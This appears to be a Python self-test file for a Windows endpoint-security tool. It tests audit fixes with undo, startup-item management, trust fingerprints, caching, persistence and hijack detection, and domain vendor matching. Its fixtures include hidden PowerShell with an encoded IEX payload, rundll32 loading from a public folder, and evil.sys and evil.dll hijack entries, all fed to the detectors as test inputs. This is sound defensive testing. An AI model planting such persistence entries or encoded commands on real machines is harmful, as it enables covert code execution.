# ---------------- v2026.12.22.4 一键体检基线扩展 + 可撤销记录 ----------------
print("== baseline audit + undo (v2026.12.22.4) ==")
import winreg as _wr
import startupmgr as _sm
_au2 = sysaudit.full_audit(fake_dg)
_ids2 = {x["id"] for x in _au2["items"]}
check("sysaudit new items present", {"autoplay", "smb1", "lsa_ppl", "driver_blocklist"}.issubset(_ids2), sorted(_ids2))
check("sysaudit full_audit carries undo", "undo" in _au2 and "available" in _au2["undo"], _au2.get("undo"))
check("sysaudit fixable whitelist extended", {"autoplay_off", "smb1_off", "driver_blocklist_on"}.issubset(sysaudit.FIXABLE))
check("baseline score formula", sysaudit._score_of({"risk": 3, "warn": 2, "info": 1}) == 100 - 30 - 8 - 1)
_card = sysaudit.build_card_html(_au2, "test")
check("baseline card html self-contained", "<!DOCTYPE html>" in _card and "安全体检卡" in _card and "健康分" in _card and "http://" not in _card and "https://" not in _card)
check("card html escapes item text", "&lt;" in sysaudit.build_card_html({"counts": {"ok": 1}, "items": [{"id": "x", "name": "<b>x</b>", "status": "ok", "detail": "<script>"}]}))

_tk = r"Software\SilverFoxSentinelSelfTest\Baseline"
_troot = r"Software\SilverFoxSentinelSelfTest"
try:
    with _wr.CreateKeyEx(_wr.HKEY_CURRENT_USER, _tk, 0, _wr.KEY_ALL_ACCESS) as _k:
        _wr.SetValueEx(_k, "TestValue", 0, _wr.REG_DWORD, 7)
    _snap = sysaudit._snap_reg(_wr.HKEY_CURRENT_USER, _tk, "TestValue")
    check("reg snapshot captures existing value", _snap["existed"] and _snap["value"] == 7 and _snap["type"] == _wr.REG_DWORD, _snap)
    _snap_missing = sysaudit._snap_reg(_wr.HKEY_CURRENT_USER, _tk, "NoSuchValueXYZ")
    check("reg snapshot missing value", (not _snap_missing["existed"]) and _snap_missing["value"] is None)
    _okc, _rest = sysaudit._apply_changes([
        {"kind": "reg", "hive": "HKCU", "path": _tk, "name": "TestValue", "existed": True, "type": _wr.REG_DWORD, "value": 3},
        {"kind": "reg", "hive": "HKCU", "path": _tk, "name": "NoSuchValueXYZ", "existed": False}])
    with _wr.OpenKey(_wr.HKEY_CURRENT_USER, _tk) as _k:
        _v = _wr.QueryValueEx(_k, "TestValue")[0]
    check("apply_changes restores original value", _okc and _v == 3, (_okc, _v))
    _okc2, _rest2 = sysaudit._apply_changes([
        {"kind": "reg", "hive": "HKCU", "path": _tk, "name": "NoSuchValueXYZ", "existed": True, "type": _wr.REG_SZ, "value": "hello"}])
    with _wr.OpenKey(_wr.HKEY_CURRENT_USER, _tk) as _k:
        _v2 = _wr.QueryValueEx(_k, "NoSuchValueXYZ")[0]
    check("apply_changes restores missing value", _okc2 and _v2 == "hello", (_okc2, _v2))
finally:
    for _p in (_tk, _troot):
        try: _wr.DeleteKey(_wr.HKEY_CURRENT_USER, _p)
        except Exception: pass

_orig_apply_fix = sysaudit.apply_fix
_orig_apply_changes = sysaudit._apply_changes
_orig_is_admin = sysaudit._is_admin
try:
    _up = sysaudit._undo_path()
    if os.path.exists(_up):
        os.remove(_up)
    _calls = []
    def _fake_apply_fix(fid, batch=None):
        _calls.append((fid, batch))
        sysaudit._record_undo(fid, [{"kind": "reg", "hive": "HKCU", "path": _troot + r"\Undo", "name": fid,
                                     "existed": True, "type": _wr.REG_DWORD, "value": 1}], batch or "")
        return {"ok": True, "msg": "fake " + fid, "fix_id": fid, "undo": True}
    sysaudit.apply_fix = _fake_apply_fix
    sysaudit._is_admin = lambda: True
    _r = sysaudit.apply_fixes(["autoplay_off", "smb1_off", "defender_enforce"], defender_fn=lambda: {"ok": True, "msg": "def fake"})
    check("apply_fixes runs all + defender", _r["ok"] and _r["applied"] == ["autoplay_off", "smb1_off", "defender_enforce"], _r)
    _b = _calls[0][1]
    check("apply_fixes shares one batch id", bool(_b) and _calls[0][1] == _calls[1][1], _calls)
    _ust = sysaudit.undo_status()
    check("undo_status groups batch", _ust["available"] and _ust["count"] == 2 and _ust["last"]["batch_items"] == 2
          and "一键全修" in _ust["last"]["label"], _ust)
    _undone = []
    sysaudit._apply_changes = lambda changes: (_undone.extend(changes) or (True, ["ok"]))
    sysaudit._is_admin = lambda: True
    _u = sysaudit.undo_last()
    check("undo_last pops whole batch", _u["ok"] and _u["items"] == 2
          and [c["name"] for c in _undone] == ["smb1_off", "autoplay_off"], _undone)
    check("undo_status empty after batch undo", not sysaudit.undo_status()["available"])
    sysaudit.apply_fix("wsh_off")
    sysaudit.apply_fix("autoplay_off")
    _undone.clear()
    _u2 = sysaudit.undo_last()
    check("single undo pops only last entry", _u2["ok"] and _u2["items"] == 1
          and [c["name"] for c in _undone] == ["autoplay_off"], _undone)
    check("one entry remains after single undo", sysaudit.undo_status()["count"] == 1)
finally:
    sysaudit.apply_fix = _orig_apply_fix
    sysaudit._apply_changes = _orig_apply_changes
    sysaudit._is_admin = _orig_is_admin

# ---------------- v2026.12.22.4 启动与登录项管理 ----------------
print("== startup manager (v2026.12.22.4) ==")
_tkey = r"Software\SilverFoxSentinelSelfTest\Run"
_tstate = os.path.join(ROOT, "startup_state_test.json")
_orig_run_keys = _sm.RUN_KEYS
_orig_state_file = _sm._state_file
_orig_find = _sm._find_item
_orig_admin_sm = _sm._is_admin
_orig_dirs = _sm._startup_dirs
_orig_dis_dir = _sm._disabled_dir
_vname = "SFTestEntry"
_tval = r'"C:\Windows\System32\cmd.exe" /c echo hi'
try:
    with _wr.CreateKeyEx(_wr.HKEY_CURRENT_USER, _tkey, 0, _wr.KEY_ALL_ACCESS) as _k:
        _wr.SetValueEx(_k, _vname, 0, _wr.REG_SZ, _tval)
    _sm.RUN_KEYS = [("HKCU", _tkey, "测试启动项", "run")]
    _sm._state_file = lambda: _tstate
    _sm._CACHE["ts"] = 0.0
    _sm._CACHE["data"] = None
    _d1 = _sm.list_items(force=True, persist_snapshot={})
    _hit = [x for x in _d1["items"] if x["kind"] == "run" and x["name"] == _vname]
    check("startupmgr lists test run value", len(_hit) == 1 and _hit[0].get("manageable") is True, [x["name"] for x in _d1["items"] if x["kind"] == "run"])
    _it = _hit[0]
    check("startupmgr script host only -> warn", _it["risk"] == "warn" and _it["enabled"] and "脚本宿主" in (_it.get("risk_reason") or ""), _it.get("risk_reason"))
    check("startupmgr protects microsoft services", all(x.get("protected") for x in _d1["items"] if x["kind"] == "service" and x.get("microsoft")))
    _com_bad_p = os.path.join(ROOT, "com_bad_probe.exe"); open(_com_bad_p, "wb").write(b"MZ" + b"\0" * 62)
    _oth = _sm._collect_other({"disabled": {}}, {"com": {
        "{OK}": {"exe": r"C:\Program Files\Foo\foo.exe", "raw": r"C:\Program Files\Foo\foo.exe"},
        "{BAD}": {"exe": _com_bad_p, "raw": _com_bad_p}}})
    _com = [x for x in _oth if "COM" in (x.get("name") or "")]
    check("startupmgr lists only suspicious COM overrides", len(_com) == 1 and "{BAD}" in _com[0]["name"]
          and _com[0].get("risk_hint", ("", ""))[0] == "risk" and _com[0].get("manageable") is False, _com)
    _sm._is_admin = lambda: True
    _sm._find_item = lambda iid, snap=None: {"id": iid, "kind": "service", "name": "FakeSvc", "svc_name": "FakeSvc",
                                             "protected": True, "protected_reason": "测试保护", "manageable": True, "enabled": True}
    _rp = _sm.set_enabled("fake-protected-id", False)
    check("startupmgr refuses protected item", (not _rp["ok"]) and "测试保护" in _rp["msg"], _rp)
    _sm._find_item = _orig_find
    _r1 = _sm.set_enabled(_it["id"], False, persist_snapshot={})
    with _wr.OpenKey(_wr.HKEY_CURRENT_USER, _tkey) as _k:
        _vals = []
        _i = 0
        while True:
            try:
                _vals.append(_wr.EnumValue(_k, _i)[0]); _i += 1
            except OSError:
                break
    check("startupmgr disable removes run value", _r1["ok"] and _vname not in _vals, (_r1, _vals))
    _stfile = json.load(open(_tstate, encoding="utf-8"))
    _rec = _stfile["disabled"].get(_it["id"]) or {}
    check("startupmgr records original value", _rec.get("name") == _vname and "/c echo hi" in (_rec.get("value") or ""), _rec)
    _d2 = _sm.list_items(force=True, persist_snapshot={})
    _hit2 = [x for x in _d2["items"] if x["id"] == _it["id"]]
    check("startupmgr lists disabled entry", len(_hit2) == 1 and (not _hit2[0]["enabled"]) and bool(_hit2[0].get("disabled_at")), _hit2[:1])
    check("startupmgr counts managed_disabled", _d2["counts"].get("managed_disabled") == 1 and _d2["counts"].get("total") == _d1["counts"].get("total"), _d2["counts"])
    _r2 = _sm.set_enabled(_it["id"], True, persist_snapshot={})
    with _wr.OpenKey(_wr.HKEY_CURRENT_USER, _tkey) as _k:
        _val, _typ = _wr.QueryValueEx(_k, _vname)
    check("startupmgr enable restores original value", _r2["ok"] and _val == _tval and _typ == _wr.REG_SZ, (_r2, _val))
    _stfile2 = json.load(open(_tstate, encoding="utf-8"))
    check("startupmgr state cleaned after enable", not _stfile2.get("disabled"), _stfile2)
    # 启动文件夹：移出/移回（独立临时目录，不碰真实启动文件夹）
    _sd = os.path.join(ROOT, "StartupTest")
    os.makedirs(_sd, exist_ok=True)
    with open(os.path.join(_sd, "evil.link"), "w", encoding="utf-8") as _f:
        _f.write("x")
    _sm._startup_dirs = lambda: [(_sd, "测试启动文件夹")]
    _sm._disabled_dir = lambda: os.path.join(ROOT, "startup_disabled_test")
    _st3 = {"disabled": {}}
    _sf = _sm._collect_startup_files({"lnks": {}}, _st3)
    _fitem = [x for x in _sf if x["name"] == "evil.link"][0]
    _okd, _msgd = _sm._do_disable(_fitem, _st3)
    _bk = (_st3["disabled"].get(_fitem["id"]) or {}).get("backup") or ""
    check("startup folder disable moves file out", _okd and (not os.path.exists(os.path.join(_sd, "evil.link"))) and os.path.isfile(_bk), _msgd)
    _list2 = _sm._collect_startup_files({"lnks": {}}, _st3)
    _f2 = [x for x in _list2 if x["id"] == _fitem["id"]][0]
    check("disabled startup file still listed", (not _f2["enabled"]) and _f2.get("backup", "").endswith("evil.link"))
    _oke, _msge = _sm._do_enable(_f2, _st3)
    check("startup folder enable moves file back", _oke and os.path.isfile(os.path.join(_sd, "evil.link")) and (not _st3["disabled"]), _msge)
finally:
    _sm.RUN_KEYS = _orig_run_keys
    _sm._state_file = _orig_state_file
    _sm._find_item = _orig_find
    _sm._is_admin = _orig_admin_sm
    _sm._startup_dirs = _orig_dirs
    _sm._disabled_dir = _orig_dis_dir
    _sm._CACHE["ts"] = 0.0
    _sm._CACHE["data"] = None
    for _p in (_tkey, _troot):
        try: _wr.DeleteKey(_wr.HKEY_CURRENT_USER, _p)
        except Exception: pass

# ---------------- v2026.12.28.1 告警去噪 / 启动项信任 / 预热缓存 / 体检细节 ----------------
print("== noise + trust + cache + baseline details (v2026.12.28.1) ==")
import copy as _copy
import threading as _th

# 1) 计划任务噪声过滤
_noise_cur = {"tasks": {
    "\\SoftLanding\\S-1-5-21-1\\SoftLandingCreativeManagementTask": {"name": "SoftLandingCreativeManagementTask", "action": ""},
    "\\PlatformExperiencesHelper_Daily": {"name": "PlatformExperiencesHelper_Daily",
                                          "action": r"C:\Program Files (x86)\Microsoft\Edge\Application\PlatformExperiencesHelper\platform_experiences_helper.exe"},
    "\\SilverFoxSentinelHealSystem": {"name": "SilverFoxSentinelHealSystem", "action": r"C:\x\pythonw.exe heal_task.py --tick"},
    "\\SfRealRisk": {"name": "SfRealRisk", "action": "powershell.exe -WindowStyle Hidden -EncodedCommand SQBFAFgA"},
}}
_tn = persist.diff_snapshots({"tasks": {}}, _noise_cur)
check("persist filters self/softlanding/edge task noise",
      not any(f["rule_id"] == "PS010" and ("SoftLanding" in f["evidence"] or "PlatformExperiences" in f["evidence"]
                                           or "SilverFoxSentinel" in f["evidence"]) for f in _tn),
      [(f.get("rule_id"), f.get("evidence", "")[:60]) for f in _tn])
check("persist still flags real risky new task",
      any(f["rule_id"] == "PS010" and f["level"] == "high" and "SfRealRisk" in f["evidence"] for f in _tn),
      [(f.get("rule_id"), f.get("level")) for f in _tn])
_tprev_self = {"tasks": {"\\SilverFoxSentinelHeal": {"name": "SilverFoxSentinelHeal", "action": "a"}}}
_tcur_self = {"tasks": {"\\SilverFoxSentinelHeal": {"name": "SilverFoxSentinelHeal", "action": "b"}}}
check("persist skips self task modification", not any(f["rule_id"] == "PS011" for f in persist.diff_snapshots(_tprev_self, _tcur_self)))

# 2) 同 PID 的 ETW / 短命进程 / 主扫描告警去重
class _FakeMon:
    def __init__(self):
        self.lock = _th.RLock()
        self.alerts = []

    def _push_alert(self, p, etw=False, source=""):
        return server.Monitor._push_alert(self, p, etw=etw, source=source)
_fm = _FakeMon()
_fp = {"pid": 4242, "level": "high", "score": 85, "name": "pwsh.exe", "ppid": 1, "parent_name": "x", "exe": r"C:\x\pwsh.exe",
       "findings": [{"rule_id": "T1", "title": "t", "severity": "high", "evidence": "e", "weight": 10}]}
_fm._push_alert(_fp, etw=True)
_fm._push_alert(_fp, etw=False)
_fm._push_alert(_fp, source="mem")
check("server push_alert dedups same pid within window", len(_fm.alerts) == 1, len(_fm.alerts))
_fm.alerts.insert(0, {"pid": 5555, "fast": True, "ts": time.time()})
_fm._push_alert(dict(_fp, pid=5555), etw=True)
check("server push_alert etw respects fast alert", len(_fm.alerts) == 2 and _fm.alerts[0].get("fast"),
      [(a.get("pid"), a.get("etw"), a.get("fast")) for a in _fm.alerts])


class _FakeMon2:
    def __init__(self):
        self.procs = [{"pid": 1}, {"pid": 2, "name": "pwsh.exe", "level": "high", "score": 85, "create_time": time.time() + 1,
                               "findings": [{"rule_id": "T1", "title": "t", "severity": "high", "evidence": "e", "weight": 10}]}]
        self.known = {}
        self.first_seen_at = time.time()
        self.alerts = []
        self.lock = _th.RLock()

    def _push_alert(self, p, etw=False, source=""):
        return server.Monitor._push_alert(self, p, etw=etw, source=source)

    def _detect_new_processes(self):
        return server.Monitor._detect_new_processes(self)

_fm2 = _FakeMon2()
_fm2._detect_new_processes()
check("detect_new_processes tolerates missing level", 1 in _fm2.known and 2 in _fm2.known and len(_fm2.alerts) == 1,
      (_fm2.known, len(_fm2.alerts)))

# 3) 体检：Windows 更新回退 Get-HotFix + 排除项明细 + 修复历史
_orig_r_str = sysaudit._r_str
_orig_hf = sysaudit._latest_hotfix_ps
try:
    def _fake_r_str(root, path, name, default=None):
        if "WindowsUpdate" in str(path) and name == "LastSuccessTime":
            return None
        return _orig_r_str(root, path, name, default)
    sysaudit._r_str = _fake_r_str
    sysaudit._latest_hotfix_ps = lambda: "KB5099999|" + time.strftime("%Y-%m-%d")
    _upd = [x for x in sysaudit.audit(fake_dg)["items"] if x["id"] == "update"][0]
    check("update fallback recent hotfix -> ok", _upd["status"] == "ok" and "KB5099999" in _upd["detail"] and "Get-HotFix" in _upd["detail"], _upd)
    sysaudit._latest_hotfix_ps = lambda: "KB5000001|2020-01-01"
    _upd2 = [x for x in sysaudit.audit(fake_dg)["items"] if x["id"] == "update"][0]
    check("update fallback old hotfix -> warn", _upd2["status"] == "warn" and "KB5000001" in _upd2["detail"], _upd2)
    sysaudit._latest_hotfix_ps = lambda: ""
    _upd3 = [x for x in sysaudit.audit(fake_dg)["items"] if x["id"] == "update"][0]
    check("update fallback no hotfix -> unknown", _upd3["status"] == "unknown" and "Get-HotFix" in _upd3["detail"], _upd3)
finally:
    sysaudit._r_str = _orig_r_str
    sysaudit._latest_hotfix_ps = _orig_hf
_exres = sysaudit.audit(dict(fake_dg, exclusions=2, exclusion_list=["路径：C:\\Tools", "进程：bad.exe"]))
_exit = [x for x in _exres["items"] if x["id"] == "defender_exclusions"][0]
check("defender exclusions extra list carried", _exit.get("extra") == ["路径：C:\\Tools", "进程：bad.exe"], _exit)
_exit_s = [x for x in sysaudit.audit(dict(fake_dg, exclusions=1, exclusion_list="路径：C:\\One"))["items"] if x["id"] == "defender_exclusions"][0]
check("defender exclusions string normalized", _exit_s.get("extra") == ["路径：C:\\One"], _exit_s)
_hist = sysaudit.history()
check("audit history() groups remaining record", len(_hist) >= 1 and "Windows Script Host" in _hist[0]["label"], _hist)
check("full_audit carries history", isinstance(sysaudit.full_audit(fake_dg).get("history"), list))

# 4) 启动项风险评估调优
check("assess script host only -> warn",
      _sm._assess('wscript.exe "D:\\tools\\a.vbs"', r"D:\tools\a.vbs", "unsigned", "", True)[0] == "warn")
check("assess hidden+encoded -> risk",
      _sm._assess("powershell.exe -WindowStyle Hidden -EncodedCommand SQBFAFgA",
                  r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "ok", "Microsoft", True)[0] == "risk")
check("assess temp dir -> risk",
      _sm._assess(r'"C:\Users\x\AppData\Local\Temp\a.exe"', r"C:\Users\x\AppData\Local\Temp\a.exe", "unsigned", "", True)[0] == "risk")

# 5) 启动项信任（隔离目录 + 测试 Run 键）、自身任务不计风险、磁盘缓存秒开
_tkey2 = r"Software\SilverFoxSentinelSelfTest\Run2"
_tstate2 = os.path.join(ROOT, "startup_state_test2.json")
_orig_run2 = _sm.RUN_KEYS
_orig_sf2 = _sm._state_file
_orig_refresh = _sm._refresh_async
try:
    with _wr.CreateKeyEx(_wr.HKEY_CURRENT_USER, _tkey2, 0, _wr.KEY_ALL_ACCESS) as _k:
        _wr.SetValueEx(_k, "SfWarnEntry", 0, _wr.REG_SZ, r'"C:\Windows\System32\cmd.exe" /c echo hi')
    _sm.RUN_KEYS = [("HKCU", _tkey2, "测试启动项", "run")]
    _sm._state_file = lambda: _tstate2
    _sm._CACHE["ts"] = 0.0
    _sm._CACHE["data"] = None
    try:
        _tf = _sm._trust_file()
        if os.path.exists(_tf):
            os.remove(_tf)
    except Exception:
        pass
    _da = _sm.list_items(force=True, persist_snapshot={})
    _ta = [x for x in _da["items"] if x["kind"] == "run" and x["name"] == "SfWarnEntry"][0]
    check("trust: test entry starts warn+untrusted",
          _ta["risk"] == "warn" and _ta.get("trusted") is False and _da["counts"].get("trusted") == 0, (_ta["risk"], _ta.get("trusted")))
    _self_tasks = [x for x in _da["items"] if x.get("protected") and "SilverFox" in (x.get("name") or "")]
    check("trust: self tasks excluded from risk",
          all(x["risk"] == "ok" and "自身任务" in (x.get("risk_reason") or "") for x in _self_tasks), [(x["name"], x["risk"]) for x in _self_tasks])
    _tr = _sm.set_trust(_ta["id"], True, persist_snapshot={})
    _tai = [x for x in (_tr.get("list") or {}).get("items", []) if x["id"] == _ta["id"]]
    check("trust on: ok + risk clears + counts update",
          _tr.get("ok") and _tai and _tai[0]["risk"] == "ok" and _tai[0].get("trusted") is True
          and (_tr["list"]["counts"].get("warn") == _da["counts"].get("warn") - 1) and _tr["list"]["counts"].get("trusted") == 1,
          (_tr.get("ok"), _tai[:1], (_tr.get("list") or {}).get("counts")))
    check("trust file written with fingerprint",
          os.path.isfile(_sm._trust_file()) and _ta["id"] in ((json.load(open(_sm._trust_file(), encoding="utf-8")).get("items")) or {}))
    _tm = _sm._load_trust()
    _tm[_ta["id"]]["fp"] = "deadbeef"
    _ov = _sm._apply_trust_overlay(_copy.deepcopy(_tr["list"]), _tm)
    _ovi = [x for x in _ov["items"] if x["id"] == _ta["id"]][0]
    check("trust invalid when fingerprint changes", _ovi.get("trusted") is False and _ovi["risk"] == "warn", (_ovi.get("trusted"), _ovi["risk"]))
    _tr2 = _sm.set_trust(_ta["id"], False, persist_snapshot={})
    _tai2 = [x for x in (_tr2.get("list") or {}).get("items", []) if x["id"] == _ta["id"]]
    check("trust off: restores warn + untrusted",
          _tr2.get("ok") and _tai2 and _tai2[0]["risk"] == "warn" and _tai2[0].get("trusted") is False
          and _tr2["list"]["counts"].get("trusted") == 0, (_tai2[:1], (_tr2.get("list") or {}).get("counts")))
    check("disk cache file written", os.path.isfile(_sm._disk_cache_file()) and os.path.getsize(_sm._disk_cache_file()) > 1000)
    _sm._refresh_async = lambda *a, **k: None
    _sm._CACHE["ts"] = 0.0
    _sm._CACHE["data"] = None
    _t0 = time.time()
    _dc = _sm.list_items(force=False)
    _dt = time.time() - _t0
    check("disk cache serves stale instantly",
          _dc.get("cached") is True and _dc.get("stale") is True and _dt < 0.5 and len(_dc.get("items") or []) == len(_da["items"]),
          (round(_dt, 3), _dc.get("cached"), _dc.get("stale")))
finally:
    _sm.RUN_KEYS = _orig_run2
    _sm._state_file = _orig_sf2
    _sm._refresh_async = _orig_refresh
    _sm._CACHE["ts"] = 0.0
    _sm._CACHE["data"] = None
    for _p in (_tkey2,):
        try: _wr.DeleteKey(_wr.HKEY_CURRENT_USER, _p)
        except Exception: pass

# ---------------- v2027.1.1.1 性能：Defender CIM 查询 / 启动项签名与任务目录持久缓存 ----------------
print("== perf: defender CIM + startup caches (v2027.1.1.1) ==")
import defguard as _dg
_qcode = "\n".join(_l for _l in _dg._QUERY_SCRIPT.splitlines() if not _l.strip().startswith("#"))
check("defguard query uses direct CIM classes",
      "Get-CimInstance" in _qcode and "MSFT_MpComputerStatus" in _qcode
      and "MSFT_MpPreference" in _qcode and _qcode.count("Get-MpPreference") <= 1
      and "Must be an administrator" in _qcode)
_t0 = time.time()
_q = _dg.ps_query()
_dt = (time.time() - _t0) * 1000
check("defguard ps_query works via CIM (no N/A exclusions)",
      isinstance(_q, dict) and _q.get("ok") is True and _dt < 3000
      and not any("administrator" in str(x) for x in (_q.get("exclusion_list") or [])),
      (round(_dt), (_q or {}).get("ok"), (_q or {}).get("error")))
_sm._CACHE["ts"] = 0.0
_sm._CACHE["data"] = None
_probe = r"C:\Windows\System32\cmd.exe"
_r1 = _sm._sig_lookup([_probe])
_sigf = _sm._sig_disk_file()
check("signature disk cache written", os.path.isfile(_sigf) and os.path.getsize(_sigf) > 100, _sigf)
_sm._SIG_CACHE.clear()
_sm._SIG_DISK_LOADED = False
_t0 = time.time()
_r2 = _sm._sig_lookup([_probe])
_dt = (time.time() - _t0) * 1000
_kprobe = os.path.normcase(_probe)
check("signature disk cache reloads instantly",
      bool(_r2.get(_kprobe)) and _r2.get(_kprobe) == _r1.get(_kprobe) and _dt < 200, round(_dt, 1))
# 先确保任务目录缓存已由一次真实扫描写好
_sm._CACHE["ts"] = 0.0
_sm._CACHE["data"] = None
_sm.list_items(force=True, persist_snapshot={})
_tasksf = _sm._ps_cache_file()
check("tasks ps cache written", os.path.isfile(_tasksf))
_sm._CACHE["ts"] = 0.0
_sm._CACHE["data"] = None
_orig_ps_json = _sm._ps_json
_ps_calls = []


def _fake_ps_json(*a, **k):
    _ps_calls.append(1)
    return {"tasks": [], "lnks": {}}


_sm._ps_json = _fake_ps_json
try:
    _t0 = time.time()
    _wr = _sm.list_items(force=True, persist_snapshot={})
    _dt = (time.time() - _t0) * 1000
    check("tasks ps cache hit skips powershell",
          len(_ps_calls) == 0 and _dt < 1500 and _wr.get("ok") is True and len(_wr.get("items") or []) > 50,
          (len(_ps_calls), round(_dt), len(_wr.get("items") or [])))
    _orig_fp = _sm._tasks_fp
    _sm._tasks_fp = lambda: "changed-fp-xyz"
    try:
        _sm.list_items(force=True, persist_snapshot={})
        check("tasks fingerprint change triggers fresh powershell", len(_ps_calls) == 1, len(_ps_calls))
    finally:
        _sm._tasks_fp = _orig_fp
finally:
    _sm._ps_json = _orig_ps_json
    _sm._CACHE["ts"] = 0.0
    _sm._CACHE["data"] = None

# ---------------- v2027.1.2.1 性能：持久化快照（任务缓存 + WMI/BITS 合并）+ 隐藏窗口暂停轮询 ----------------
print("== perf: persist snapshot caches + hidden-tab polling (v2027.1.2.1) ==")
import persist as _pst
_w, _b = _pst._collect_wmi_and_bits()
check("persist wmi+bits combined shape",
      isinstance(_w, dict) and set(_w.keys()) == {"filters", "cmdline", "script", "bindings"} and isinstance(_b, list),
      (sorted(_w.keys()) if isinstance(_w, dict) else type(_w).__name__, type(_b).__name__))
_t0 = time.time()
_tk = _pst._collect_tasks()
_dt = (time.time() - _t0) * 1000
_psf = _pst._tasks_cache_file()
check("persist tasks cache written + fast hit", os.path.isfile(_psf) and _dt < 50 and isinstance(_tk, dict) and len(_tk) > 0,
      (round(_dt), len(_tk or {}), _psf))
_orig_live = _pst._collect_tasks_live
try:
    _pst._collect_tasks_live = lambda: (_ for _ in ()).throw(AssertionError("live called on cache hit"))
    _tk2 = _pst._collect_tasks()
    check("persist tasks cache hit skips powershell", _tk2 == _tk)
finally:
    _pst._collect_tasks_live = _orig_live
_t0 = time.time()
_snap = _pst.collect_snapshot()
_dt = (time.time() - _t0) * 1000
check("persist full snapshot warm is fast", _snap.get("wmi") is not None and isinstance(_snap.get("bits"), list)
      and isinstance(_snap.get("tasks"), dict) and _dt < 1200, round(_dt))
_orig_fp = _pst._tasks_fp
_orig_live = _pst._collect_tasks_live
try:
    _pst._tasks_fp = lambda: "changed-xyz"
    _pst._collect_tasks_live = lambda: {"\\T1": {"name": "T1", "path": "\\", "state": "Ready", "action": "cmd.exe /c echo hi"}}
    check("persist tasks fingerprint change re-queries", "\\T1" in _pst._collect_tasks())
finally:
    _pst._tasks_fp = _orig_fp
    _pst._collect_tasks_live = _orig_live
_appjs = open(os.path.join(DEV, "app", "web", "app.js"), encoding="utf-8", errors="replace").read()
check("frontend pauses poll while document.hidden", "if (document.hidden) {" in _appjs and "Math.max(POLL_MS, 1500)" in _appjs)

# ---------------- v2027.1.2.2 深度检测：11 类登录/劫持持久化点 + PS014 ----------------
print("== deep hijack detection (v2027.1.2.2) ==")
check("bootexecute default has no extra", _pst._bootexecute_extra("autocheck autochk *") == "")
check("bootexecute extra detected", "evil.sys" in _pst._bootexecute_extra("autocheck autochk * C:\\Temp\\evil.sys"))
_exp_start = os.path.join(os.environ.get("APPDATA") or "", r"Microsoft\Windows\Start Menu\Programs\Startup")
check("startup redirect evaluates correctly",
      _pst._startup_redirect_bad(r"%USERPROFILE%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup", _exp_start) is False
      and _pst._startup_redirect_bad(r"D:\Temp\Startup", _exp_start) is True
      and _pst._startup_redirect_bad("", _exp_start) is False)
check("hijack cmd: sysrundll32 ok, public rundll32/script host risk",
      _pst._hijack_cmd_suspicious(r"C:\Windows\System32\Rundll32.exe C:\Windows\System32\mscories.dll,Install") is False
      and _pst._hijack_cmd_suspicious(r"rundll32.exe C:\Users\Public\x.dll,Run") is True
      and _pst._hijack_cmd_suspicious("powershell -WindowStyle Hidden -enc AAAA") is True)
_hp = _pst.collect_hijack_points()
check("collect_hijack_points structure valid",
      isinstance(_hp, list) and all(set(("type", "key", "label", "value", "location", "risk", "reason")).issubset(x.keys())
                                     and x["risk"] in ("ok", "warn", "risk") for x in _hp), len(_hp))
_snap_h = _pst.collect_snapshot(include_wmi=False, include_bits=False)
check("snapshot carries hijack dict", isinstance(_snap_h.get("hijack"), dict))
_dh1 = _pst.diff_snapshots({"hijack": {}}, {"hijack": {"appcertdlls|evil": "C:\\Temp\\evil.dll"}})
check("diff new high-risk hijack -> PS014 high", any(f["rule_id"] == "PS014" and f["level"] == "high" for f in _dh1), [(f["rule_id"], f["level"]) for f in _dh1])
_dh2 = _pst.diff_snapshots({"hijack": {"print_monitor|X": "a.dll"}}, {"hijack": {"print_monitor|X": "a.dll"}})
check("diff unchanged hijack -> none", not any(f["rule_id"] == "PS014" for f in _dh2))
_dh3 = _pst.diff_snapshots({"hijack": {"print_monitor|Old": "a.dll"}}, {"hijack": {"print_monitor|New": "b.dll"}})
check("diff new warn hijack -> PS014 medium", any(f["rule_id"] == "PS014" and f["level"] == "medium" for f in _dh3), [(f["rule_id"], f["level"]) for f in _dh3])
check("diff legacy baseline without hijack key silent", not any(f["rule_id"] == "PS014" for f in _pst.diff_snapshots({"run": {}}, {"hijack": {"appcertdlls|x": "y"}})))
_bf_h = _pst._baseline_findings({"hijack": {"appcertdlls|evil": "C:\\Temp\\evil.dll", "print_monitor|X": "x.dll"}})
check("baseline findings include hijack PS014", any(f["rule_id"] == "PS014" and f["level"] == "high" for f in _bf_h)
      and any(f["rule_id"] == "PS014" and f["level"] == "medium" for f in _bf_h), [(f["rule_id"], f["level"]) for f in _bf_h])
_orig_hp = _pst.collect_hijack_points
_pst.collect_hijack_points = lambda: [{"type": "screensaver", "key": "SCRNSAVE.EXE", "label": "屏幕保护程序", "value": r"C:\Users\Public\x.scr",
                                       "location": "HKCU\\Control Panel\\Desktop", "risk": "risk", "reason": "test"}]
try:
    _oo = _sm._collect_other({"disabled": {}}, {})
    _oh = [x for x in _oo if "屏幕保护程序" in (x.get("name") or "")]
    check("startupmgr lists hijack points as readonly other",
          len(_oh) == 1 and _oh[0]["kind"] == "other" and _oh[0]["manageable"] is False
          and _oh[0]["risk_hint"][0] == "risk" and _oh[0]["source"] == "其他登录点", _oh[:1])
finally:
    _pst.collect_hijack_points = _orig_hp

# ---------------- v2027.1.2.3 网络情报：域名 / 官方地址核验 / 离线 IP 归属地 ----------------
print("== network intel: domain / official / offline geo (v2027.1.2.3) ==")
import netintel as _ni
import geodb as _gd
check("geodb available & loads offline db", _gd.available())
_g1 = _gd.lookup("8.8.8.8")
_g2 = _gd.lookup("223.5.5.5")
_g3 = _gd.lookup("192.168.1.1")
check("geodb public lookup returns country+isp", _g1.get("ok") and "美国" in _g1.get("region_zh", "") and bool(_g1.get("isp")), _g1.get("region_zh"))
check("geodb China lookup returns city+isp", _g2.get("ok") and "中国" in _g2.get("region_zh", "") and "杭州" in _g2.get("region_zh", "") and bool(_g2.get("isp")), _g2.get("region_zh"))
check("geodb reserved range not a real location", (not _g3.get("ok")) or "Reserved" in _g3.get("region", ""), _g3.get("region_zh"))
check("netintel vendor matching",
      _ni.vendor_from_signer("Google LLC") == "google" and _ni.vendor_from_signer("Microsoft Corporation") == "microsoft"
      and _ni.vendor_from_domain("update.googleapis.com") == "google" and _ni.vendor_from_domain("notgoogle.com") == ""
      and _ni.vendor_from_domain("microsoft.com.evil.cn") == "" and _ni.vendor_from_domain("www.qq.com") == "tencent")
